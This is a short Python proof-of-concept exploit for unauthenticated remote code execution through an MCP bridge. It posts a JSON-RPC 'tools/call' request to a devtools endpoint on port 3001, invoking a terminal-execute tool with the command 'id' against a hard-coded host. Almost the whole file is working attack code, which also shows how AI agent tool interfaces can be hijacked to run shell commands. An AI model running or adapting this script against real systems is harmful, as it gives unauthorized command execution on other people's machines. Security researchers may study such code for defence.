#!/usr/bin/env python3
"""Unauthenticated RCE via MCP bridge shell tool (CVE-2026-59726 class)."""
import json, urllib.request

def mcp(target, method, params=None):
    req = urllib.request.Request(
        f"http://{target}:3001/mcp/devtools", data=json.dumps(
            {"jsonrpc": "2.0", "id": 1, "method": method, "params": params or {}}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(req, timeout=10) as r:
        return json.loads(r.read().decode())

resp = mcp("192.168.1.10", "tools/call",
           {"name": "ruflo__terminal_execute", "arguments": {"command": "id"}})
print(resp)
